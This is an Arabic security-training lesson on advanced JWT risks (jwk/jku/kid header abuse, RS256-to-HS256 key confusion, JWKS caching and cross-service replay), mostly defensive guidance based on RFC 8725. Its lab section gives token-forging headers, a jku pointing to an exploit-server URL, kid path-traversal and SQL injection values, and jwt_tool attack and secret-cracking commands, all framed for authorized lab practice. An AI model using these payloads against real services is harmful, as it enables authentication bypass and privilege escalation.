---
id: LSN-041
title: Advanced JWT Risks (JWKS/jku/kid, Key Confusion, and Cross-Service Reuse)
level: 2
module: MOD-04
prereqs: [LSN-015, LSN-028, LSN-039]
concepts: [jwt-advanced, rfc8725, jku, jwk, x5u, kid, key-confusion, jwks-caching]
labs: [LAB-012]
assessment: ASM-003
sources: [SRC-0011, SRC-0033, SRC-0046, SRC-0078]
status: complete
verified: 2026-12-30
---

# `LSN-041`: مخاطر ومزالق `JWT` المتقدمة (`RFC 8725`)

بعد هذا الدرس ستستطيع تحليل الحقول المتقدمة في رأس `JWT` (**`jku`, `jwk`, `x5u`, `kid`**)، وتفسير كيف تتحول الثقة بها إلى تزوير هوية أو `SSRF` أو `Path Traversal`/`SQLi`، وتمييز أخطاء التوجيه عبر الخدمات (`JWKS Caching` و`Cross-Service Replay`)، وتصميم بنية تحقق مقاومة للخطأ تمامًا وفق **`RFC 8725`**.

## الهدف التعليمي

في `LSN-015` غطّينا بنية `JWT` الأساسية والخوارزمية (`alg`). لكن في الأنظمة المؤسسية متعددة الخدمات (`Microservices`/`OIDC`), تظهر مشاكل أعقد في **آلية اكتشاف مفتاح التحقق نفسها**! أي خلل في كيفية اختيار المفتاح يسقط قوة التشفير تمامًا.

## المتطلبات

- إتمام [LSN-015](../../L1_core-web-vulns/L1-03_sessions-and-jwt/lesson.md) و[LSN-028](../../L1_core-web-vulns/L1-16_ssrf/lesson.md) و[LSN-039](../L2-11_oauth-oidc/lesson.md).

## الشرح النظري

### 1. أخطر حقول `Header` عند اختيار المفتاح (`RFC 8725`, `SRC-0011`, `SRC-0078`)

| الحقل | الغرض القياسي | الخطر المعماري عند سوء الاستخدام | الضابط الجذري الصحيح |
|---|---|---|---|
| **`jwk`** | تضمين مفتاح عام داخل رأس الرمز | إذا قبلت المكتبة المفتاح المرفق، يمكن لأي مرسل توقيع رمز بمفتاحه الخاص! | **رفض `jwk` المضمن تمامًا** للتحقق من هوية الرموز |
| **`jku` / `x5u`** | رابط `URL` لجلب مفاتيح `JWKS`/شهادات | يفتح خطر قبول خادم مفاتيح خارجي غير موثوق + **`SSRF`** (`SRC-0033`) | تجاهل `jku`/`x5u` كليًا وجلب `JWKS` فقط من عنوان ثابت ومضبوط مسبقًا في التهيئة |
| **`kid`** | معرّف لاختيار مفتاح من مجموعة `JWKS` | إذا استُخدم في مسار ملف أو استعلام `SQL` قد يحدث `Path Traversal` أو `SQLi` | معاملة `kid` كمفتاح قاموس بحروف مسموحة وقائمة بيضاء فقط |
| **`alg`** | اسم خوارزمية التوقيع | `none` أو `Key Confusion` (`HS256` بمفتاح `RSA` العام) | تثبيت `algorithms=["RS256"]` أو `["ES256"]` / `["EdDSA"]` |

```mermaid
flowchart TD
    T["JWT وارد"] --> A{"هل جرى التحقق من typ و alg الثابتة؟"}
    A -->|لا| REJ["رفض 401"]
    A -->|نعم| K{"من أين يُجلَب مفتاح التحقق؟"}
    K -->|"من jwk/jku/x5u داخل الرمز!"| VULN["انهيار كامل لنموذج الثقة (+ SSRF محتمل)"]
    K -->|"من JWKS URL ثابت ومحدَّث بالخادم عبر kid كمعرّف قاموس"| SAFE["تحقق سليم + فحص iss/aud/exp/nbf"]
```

### 2. فخاخ التوجيه عبر الخدمات (`JWKS`, `typ`, `Issuer Confusion`)

- **خلط أنواع الرموز (`typ`):** يجب تمييز `Access Token` عن `ID Token` وعن `Refresh Token` (مثال: `typ: at+jwt` أو مطالبات صريحة) كي لا يُقبل رمز مخصص لغرض كبديل لآخر.
- **غياب تدوير `JWKS` الآمن أو تخزينه للأبد:** يجب أن يدعم الخادم تحديث `JWKS` بأمان مع `Rate Limit` لمنع إغراق `IdP` بطلبات `kid` مجهولة عشوائية (`Cache-Busting DoS`)!
- **إعادة استخدام الرمز بين الخدمات (`Cross-Service Replay`):** حتى بوجود `JWKS` ثابت، غياب فحص `aud` و`scope` يسمح بتمرير رمز خدمة لخدمة أخرى.

### 3. مقارنة تصميمات إدارة المفاتيح

| الأسلوب | مستوى الأمان | مناسب لـ |
|---|---|---|
| مفتاح سري مشترك (`HS256`) عبر كل الخدمات | متوسط (نقطة فشل واحدة بكل خدمة) | خدمة واحدة صغيرة فقط |
| مفتاح غير متماثل + `JWKS` ثابت محلي/مخزن | **مرتفع** (تدوير سهل وعزل المفتاح الخاص) | أنظمة `Microservices` و`SSO` |
| `Opaque Reference Token` (+ `Introspection` خادمي) | **مرتفع مع إبطال فوري** | الأنظمة شديدة الحساسية التي تتطلب إلغاءً لحظيًا |

## كيف تعمل الميزة طبيعيًا؟

عند إعداد خدمة `API` خلف `IdP` معروف، يثبّت المطور عنوان `JWKS_URL` الثابت و`ISSUER` و`AUDIENCE` و`ALLOWED_ALGS = ["RS256"]` في متغيرات البيئة. عند وصول رمز، تبحث المكتبة عن `kid` في القاموس المحلي المجلوب من `JWKS_URL` الثابت (بلا أي قراءة من ملف أو `SQL` وبلا ثقة بـ `jku`/`jwk`)، وتحدّث النسخة المخزنة مؤقتًا فقط عند الحاجة وضمن حد معدل آمن.

## موضع الخلل وسببه

1. الثقة بأي حقل في `Header` غير الموثوق (`jku`, `jwk`, `x5u`, `alg`, `kid`) لتوجيه منطق جلب المفتاح أو اختياره.
2. عدم فرض `typ` و`aud` و`iss` مما يؤدي لقبول رمز خاطئ الغرض أو الخدمة.
3. تخزين مفتاح `HS256` داخل مستودع عام أو استخدام كلمة مرور قصيرة يمكن تخمينها محليًا.

## سيناريو واقعي (مفاهيمي)

خدمة `API` تستخدم `JWKS` مع عدة مفاتيح. لتحقيق "المرونة"، قرأ المطور حقل `jku` من رأس `JWT` دون التحقق من النطاق ومرّره لمكتبة `HTTP` لجلب مفاتيح التحقق! هنا ينهار الضمان التشفيري وتنفتح نافذة `SSRF` في سطر واحد. الإصلاح: حذف الاعتماد على `jku` كليًا وجلب المفاتيح من `settings.JWKS_URL` الثابت فقط.

## طرق الاكتشاف (المصرح بها وغير المُدمّرة)

- في مراجعة الكود (`CAP-01`): ابحث عن `jku`, `jwk`, `x5u`, `kid`, `get_unverified_header`, `algorithms`, `verify_aud`, وتأكد من عدم وجود أسرار `JWT` ثابتة أو ضعيفة في الكود.
- في مختبر **`PortSwigger JWT`** (`LAB-012`)، تدرب على تشخيص هذه الأخطاء بأمان.
- تذكّر دائمًا قاعدة `OPSEC`: لا تفك رموز برامج حقيقية على مواقع خارجية!

## خطوات التطبيق العملية وطلبات `JWT` الخام (`JWT Editor` / `jwt_tool` في `LAB-012`)

1. ثبّت إضافة **`JWT Editor`** من `BApp Store` (وتكملها أداة `jwt_tool` من `CLI` لفحص الحالات الجماعية محليًا) وحلّ مختبرات [LAB-012](../../../02_labs/remote/LAB-012/brief.md): `jwk` header injection ← `jku` header injection ← `kid` path traversal ← `algorithm confusion` (`RS256 → HS256`).
2. **أمثلة رؤوس `JWT` خام مفكوكة لنمذجة كل هجوم داخل المختبر:**

```json
// 1) تضمين مفتاح العام الخاص بك داخل رأس jwk (JWT authentication bypass via jwk header injection):
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": { "kty": "RSA", "kid": "attacker-key-1", "n": "<YOUR_PUBLIC_N>", "e": "AQAB" }
}

// 2) توجيه الخادم نحو JWKS تتحكم به (على Exploit Server في المختبر):
{
  "alg": "RS256",
  "typ": "JWT",
  "kid": "attacker-key-1",
  "jku": "https://EXPLOIT_SERVER.exploit-server.net/jwks.json"
}

// 3) اجتياز مسار في kid وتوقيع HS256 بسلسلة فارغة مطابقة لمحتوى /dev/null:
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "../../../../dev/null"
}
```

*(لتحويل **`RS256 → HS256`** عمليًا: اجلب المفتاح العام من `/.well-known/jwks.json` أو `/jwks.json`، حوّله إلى `PEM` بالضبط المطابق لما يستخدمه الخادم — أحيانًا `PKCS#1` مقابل `PKCS#8` أو بوجود `\n` أخير! — ثم استخدم `JWT Editor → New Symmetric Key` بحفظ بايتات الـ `PEM` المرمّزة `Base64` ووقّع بـ `HS256` مع تغيير `"sub":"administrator"`).*

3. **فحوص `jwt_tool` السريعة (على رمز مختبر أو حسابك التجريبي محليًا — لا تستخدم مواقع فك خارجية أبدًا!):**

```bash
# فحص سريع لتبديل الخوارزمية (alg:none + Key Confusion + ضعف سر HS256):
python3 jwt_tool.py "$LAB_JWT" -M at -t https://LAB_HOST.web-security-academy.net/admin -rc "session=$LAB_JWT"

# استهداف قاموس صغير لكشف سر HS256 ضعيف داخل المختبر:
python3 jwt_tool.py "$LAB_JWT" -C -d /path/to/small-secrets.txt
```

4. **فحص حالات الحافة ومزالق `Triage`:**
   - **تبديل `typ` و`aud` بين خدمات `Microservices`:** جرّب أخذ `ID Token` وإرساله لـ `API` تطلب `Access Token`، أو أخذ `Access Token` من خدمة `staging`/تطبيق جوال وتمريره لنقطة إدارية (`Cross-Service Replay`).
   - **`kid` وحقن `SQL` أو `Command Injection`:** إذا أعاد الخادم `500` عند إرسال `kid: "'"` أو `kid: "test' UNION SELECT 'KEY'--"`، اختبر التحقق بتوقيع متطابق مع `'KEY'`.
   - **تقارير `HackerOne` حقيقية للتشريح:** [8x8 #3800870](https://hackerone.com/reports/3800870) (`RS256 → HS256 Confusion`) · [IBB / Argo CD #1889161](https://hackerone.com/reports/1889161) (`Missing aud Check`).
   - **مزلقة `Triage`:** الإبلاغ عن «`JWT` لا يحوي `exp` قصيرًا» أو «أستطيع فك `Payload` بـ `Base64`» يُغلق `Informative/N/A` فورًا؛ `JWT` موقَّع لا مُشفَّر (`JWS` ≠ `JWE`)! يجب إثبات تزوير توقيع أو `Replay` عبر خدمة أخرى أو تصعيد صلاحية فعلي.

## المختبر ورابطه وطريقة تشغيله

- **المختبر المرتبط:** `LAB-012` (`PortSwigger Academy — JWT`, `SRC-0063`, `SRC-0078`). مجاني عن بُعد ولا يحتاج `Docker`.

## التمارين

نفّذ التمارين المتدرجة الأربعة في [exercises.md](exercises.md). الحلول المعزولة في [SOL-L2-13.md](../../../04_solutions/SOL-L2-13.md).

## معايير الأداء

يتحقق الأداء الجيد عندما تفحص مصدر المفتاح قبل التوقيع، وتشرح أخطار `jku`/`jwk`/`kid`/`typ`/`aud`، وتقترح معمارية `JWKS` ثابتة وآمنة ضد إساءة التحديث.

## الأخطاء الشائعة والتشابهات

| الخطأ الشائع | التصحيح الدقيق |
|---|---|
| الظن أن اختيار `RS256` يحمي من جميع عيوب `JWT` | تبقى أخطار `jku`, `jwk`, `kid`, `Key Confusion`, وغياب `aud`/`iss` قائمة! |
| جلب `JWKS` مجددًا في كل مرة يصل فيها `kid` مجهول دون `Rate Limit` | يفتح باب ضغط على `IdP` (`DoS`)؛ استخدم تخزينًا مؤقتًا وتهدئة (`Cooldown`) |
| إغفال التحقق من نوع الرمز (`typ`) | قد يُقبل `ID Token` بدل `Access Token` إن لم يُتحقّق من الغرض |

## مصادر مرجعية محققة

- `SRC-0011`: [RFC 8725 — JWT Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725.html).
- `SRC-0033`: [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
- `SRC-0046`: [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html).
- `SRC-0078`: [PortSwigger JWT Attacks](https://portswigger.net/web-security/jwt).

## شرط الإتقان القابل للقياس

تُعد متقنًا لهذا الدرس (`Hunting-First`) إذا استطعت: (1) حلّ مختبرين على الأقل من **`JWT`** في [LAB-012](../../../02_labs/remote/LAB-012/brief.md) (`Solved`) — أحدهما `jwk`/`jku` أو `kid` والآخر `RS256 → HS256` — وحفظ الرمز والطلب الخام، (2) شرح أخطار `aud`/`typ`/`Cross-Service Replay` ومقارنة `Opaque Token`، (3) كتابة تقرير موجز يتجنب مصيدة «`JWT` قابل للفك» *(تصميم `JWKS` الثابت إضافة اختيارية +1)*، و(4) تحقيق `>= 4/5` في [self-check.md](self-check.md).
